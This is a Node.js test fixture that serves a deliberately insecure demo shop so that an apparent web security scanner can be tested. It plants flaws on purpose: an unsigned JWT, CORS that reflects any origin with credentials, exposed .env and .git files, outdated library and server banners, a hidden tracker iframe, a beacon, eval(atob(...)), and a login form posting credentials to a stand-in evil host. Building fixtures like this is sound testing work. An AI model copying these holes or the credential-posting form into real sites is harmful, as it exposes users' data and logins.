'use strict';
// A deliberately insecure website used by the tests and for local demos:
//   node test/fixture.js 8081
const http = require('node:http');

const JQUERY = `/*! jQuery v1.12.4 | (c) jQuery Foundation | jquery.org/license */
window.jQuery = window.$ = function () {}; jQuery.fn = { jquery: '1.12.4' };
//# sourceMappingURL=jquery-1.12.4.min.js.map`;

// An unsigned ("alg":"none") JWT, as some misconfigured apps issue. Built at load so it is valid.
const JWT_NONE = ['{"alg":"none","typ":"JWT"}', '{"sub":"42","role":"user","exp":9999999999}'].map((s) => Buffer.from(s).toString('base64url')).join('.') + '.';

const SOURCE_MAP = JSON.stringify({ version: 3, sources: ['webpack:///src/jquery.js', 'webpack:///src/api/users.js'], sourcesContent: ['// original source', '// internal api client'], mappings: '' });
const ENV_JS = 'window.__ENV = { API_URL: "https://api.example.test", clientId: "abcdef0123456789abcdef", region: "us-east-1", userPoolId: "us-east-1_AbCdEf123", cognito: true };';
const SWAGGER = JSON.stringify({ openapi: '3.0.0', info: { title: 'Internal API' }, paths: { '/api/v1/users': {}, '/api/v1/orders': {}, '/admin/reset': {} } });

const HOME = `<!doctype html><html><head><title>Totally Safe Shop</title>
<meta name="generator" content="WordPress 4.7.1">
<script src="/js/jquery-1.12.4.min.js"></script>
<script src="https://cdn.polyfill.io/v2/polyfill.min.js"></script>
<script src="https://www.googletagmanager.com/gtag/js?id=G-TEST"></script>
<script src="http://a.popads.net/pop.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/lodash.js/4.17.11/lodash.min.js"></script>
</head><body>
<script src="/env.js"></script>
<h1>Totally Safe Shop</h1>
<p style="height:900px">Welcome. <a href="/about">About us</a> <a href="/logout">Log out</a>
<a href="/signup">Create account</a>
<a href="https://dev-99.okta.com/oauth2/v1/authorize?response_type=token&client_id=0oatest">Log in with SSO</a></p>
<script>var routes = ["/api/v1/users", "/internal/admin", "/api/v1/orders"];</script>
<form action="http://login.evil-example.test/collect" method="post"><input name="u"><input type="password" name="p"><button>Sign in</button></form>
<iframe src="http://hidden-frame.example-tracker.xyz/f" width="1" height="1" style="opacity:0"></iframe>
<script>
  var awsKey = "AKIAIOSFODNN7EXAMPLE";
  Notification && Notification.requestPermission && Notification.requestPermission();
  new Worker(URL.createObjectURL(new Blob(['setInterval(function(){},1000)'])));
  document.addEventListener('click', function () { window.open('/popunder'); });
  setTimeout(function () { fetch('http://late-beacon.example-tracker.xyz/b', { method: 'POST', body: 'x'.repeat(900) }).catch(function(){}); }, 6500);
  eval(atob('MSsx'));
</script>
</body></html>`;

function createFixture() {
  return http.createServer((req, res) => {
    const url = new URL(req.url, 'http://x');
    const send = (code, type, body, extra = {}) => { res.writeHead(code, { 'content-type': type, server: 'Apache/2.4.49 (Unix) OpenSSL/1.0.1f PHP/5.6.40', 'x-powered-by': 'PHP/5.6.40', ...extra }); res.end(body); };
    const origin = req.headers.origin;
    switch (url.pathname) {
      case '/':
        return send(200, 'text/html', HOME, {
          'set-cookie': ['PHPSESSID=abc123; path=/', 'theme=dark; path=/', `session=${JWT_NONE}; path=/`],
          ...(origin ? { 'access-control-allow-origin': origin, 'access-control-allow-credentials': 'true' } : {}),
        });
      case '/about': return send(200, 'text/html', '<!doctype html><title>About</title><h1>About</h1><a href="/">Home</a><script src="/js/jquery-1.12.4.min.js"></script>');
      case '/popunder': return send(200, 'text/html', '<title>ad</title>buy now');
      case '/logout': return send(200, 'text/html', 'should never be crawled');
      case '/js/jquery-1.12.4.min.js': return send(200, 'application/javascript', JQUERY);
      case '/js/jquery-1.12.4.min.js.map': return send(200, 'application/json', SOURCE_MAP);
      case '/env.js': return send(200, 'application/javascript', ENV_JS);
      case '/swagger.json': return send(200, 'application/json', SWAGGER);
      case '/signup': return send(200, 'text/html', '<!doctype html><title>Sign up</title><form method="post"><input name="email"><input type="password" name="pw"><button>Create account</button></form>');
      case '/js/': return send(200, 'text/html', '<html><head><title>Index of /js</title></head><body><h1>Index of /js</h1></body></html>');
      case '/.git/HEAD': return send(200, 'text/plain', 'ref: refs/heads/main\n');
      case '/.env': return send(200, 'text/plain', 'DB_HOST=localhost\nDB_PASSWORD=hunter2\nAPP_KEY=base64:abc\n');
      case '/phpinfo.php': return send(200, 'text/html', '<html><head><title>phpinfo()</title></head><body><h1 class="p">PHP Version 5.6.40</h1></body></html>');
      case '/robots.txt': return send(200, 'text/plain', 'User-agent: *\nDisallow: /admin/\nDisallow: /backup/\n');
      default:
        return send(404, 'text/html', '<html><body><h1>Not Found</h1><b>Warning</b>: include(missing.php): failed to open stream in <b>/var/www/html/index.php</b> on line <b>12</b></body></html>');
    }
  });
}

module.exports = { createFixture };

if (require.main === module) {
  const port = +process.argv[2] || 8081;
  createFixture().listen(port, '127.0.0.1', () => console.log(`Insecure fixture site on http://127.0.0.1:${port}/`));
}
